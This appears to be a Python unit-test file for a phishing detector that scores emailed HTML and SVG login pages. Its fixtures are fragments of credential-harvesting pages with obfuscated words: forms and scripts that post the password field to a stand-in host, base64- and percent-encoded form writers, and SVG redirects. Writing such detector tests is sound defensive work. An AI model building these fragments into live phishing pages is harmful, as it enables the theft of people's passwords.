# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Web pages and pictures that come with a mail and are after a password (loginpage.py). Incomplete texts with made-up addresses that are only
rated, never shown; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import base64
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import loginpage as L

P = lambda s: s.replace('~~', '')
FAR = 'https://a.example.invalid/next.php'
FIELDS = '<input type="email" name="u" value="%s"><input type="pass~~word" name="p"><button>Sign in</button>'
FORM = '<html><title>%s</title><body><form action="%s" method="post">' + FIELDS + '</form></body></html>'
SENDS = '<html><title>%s</title><body>' + FIELDS + '<script>%s</script></body></html>'
SVG = '<svg xmlns="http://www.w3.org/2000/svg">%s</svg>'
b64 = lambda s: base64.b64encode(P(s).encode()).decode()
HIGH = {
    'the address is filled in': ('a.html', FORM % ('Sign in', FAR, 'jo@example.com')),
    'in the name of Microsoft': ('a.html', FORM % ('Microsoft account - Sign in', FAR, '')),
    'in the name of DHL': ('a.html', FORM % ('DHL Express | Track', FAR, '')),
    'script, address filled in': ('a.html', SENDS % ('Sign in', 'jo@example.com', 'fe~~tch("%s",{method:"POST",body:p.value})' % FAR)),
    'script, name for the address': ('a.html', SENDS % ('Outlook', '', 'const api="%s";$.po~~st(api,{p:p.value})' % FAR)),
    'older script': ('a.html', SENDS % ('Adobe Acrobat', '', 'var x=new XMLHttpRequest();x.open("POST","%s");x.send(p.value)' % FAR)),
    'packed as base64': ('a.html', '<html><script>document.wri~~te(at~~ob("' + b64(FORM % ('Sign in', FAR, '')) + '"))</script></html>'),
    'packed as numbers': ('a.html', '<html><script>document.wri~~te(unesc~~ape("' + ''.join('%%%02X' % x for x in P(FORM % ('Sign in', FAR, '')).encode()) + '"))</script></html>'),
    'picture with a form': ('a.svg', SVG % ('<foreignObject><form action="' + FAR + '">' + FIELDS % '' + '</form></foreignObject>')),
    'picture that goes on': ('a.svg', SVG % '<script>window.location.href="https://a.example.invalid/x"</script>'),
    'picture that hides where': ('a.svg', SVG % ('<script><![CDATA[location.replace(at~~ob("' + b64('https://a.example.invalid/x') + '"))]]></script>')),
}
MEDIUM = {
    'script only': ('a.html', SENDS % ('Sign in', '', 'fe~~tch("%s",{method:"POST",body:p.value})' % FAR), L.SENDS),
    'hidden address': ('a.html', '<html><script>location.href=at~~ob("' + b64('https://a.example.invalid/x') + '")</script></html>', L.HIDDEN),
    'your address in the link': ('a.html', '<html><script>location.href="https://a.example.invalid/#"+at~~ob("' + b64('jo@example.com') + '")</script></html>', L.TO_YOU),
    'your address, sent on': ('a.html', '<html><meta http-equiv="refresh" content="0;url=https://a.example.invalid/l?e=jo@example.com"></html>', L.TO_YOU),
}
FINE = {
    'own server': ('a.html', FORM % ('Microsoft account', '/login', 'jo@example.com')),
    'company server': ('a.html', FORM % ('Sign in', 'https://192.168.1.5/login', 'admin@example.com')),
    'saved page of the brand': ('a.html', FORM % ('Microsoft account', 'https://login.microsoftonline.com/x', 'jo@example.com')),
    'saved page of a shop': ('a.html', '<!-- saved from url=(0022)https://shop.example.com/ -->' + FORM % ('Shop', 'https://login.shop.example.com/in', 'jo@example.com')),
    'example text': ('a.html', FORM.replace('value=', 'placeholder=') % ('Sign in', FAR, 'you@example.com')),
    'no password': ('a.html', '<html><title>Microsoft Teams help</title><form action="%s"><input name="q"></form></html>' % FAR),
    'page that asks its own server': ('a.html', SENDS % ('App', '', 'fetch("/api/login",{method:"POST",body:p.value})')),
    'page that only reads': ('a.html', SENDS % ('App', '', 'fetch("https://a.example.invalid/list.json").then(show)')),
    'documentation that goes on': ('a.html', '<html><meta http-equiv="refresh" content="0;url=https://docs.example.org/latest/"></html>'),
    'mail link': ('a.html', '<html><a href="https://example.org/?mail=jo@example.com">x</a></html>'),
    'chart': ('a.svg', SVG % '<script>document.querySelectorAll("g").forEach(g=>g.onclick=()=>zoom(g));var p=window.location.search</script>'),
    'picture with a link on click': ('a.svg', SVG % '<script>g.onclick=function(){window.open("https://example.org/doc")}</script>'),
}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class LoginPages(unittest.TestCase):
    def test_pages_after_a_password(self):
        for k, (name, text) in HIGH.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(name, text)[0], 45)

    def test_pages_worth_a_look(self):
        for k, (name, text, why) in MEDIUM.items():
            with self.subTest(k):
                score, have = rate(name, text)
                self.assertIn(why, have)
                self.assertTrue(20 <= score < 45, score)

    def test_ordinary_pages(self):
        for k, (name, text) in FINE.items():
            with self.subTest(k):
                self.assertEqual(L.signs(name, P(text)), [])

    def test_a_large_page_does_not_take_long(self):
        for text in ('<input type="password" value="', 'location.href=', 'fetch("https://a.example.invalid', '<title>', 'a="https://a.example.invalid";'):
            with self.subTest(text[:12]):
                start = time.perf_counter()
                L.signs('a.html', '<input type="password">' + text * (3_000_000 // len(text)))
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
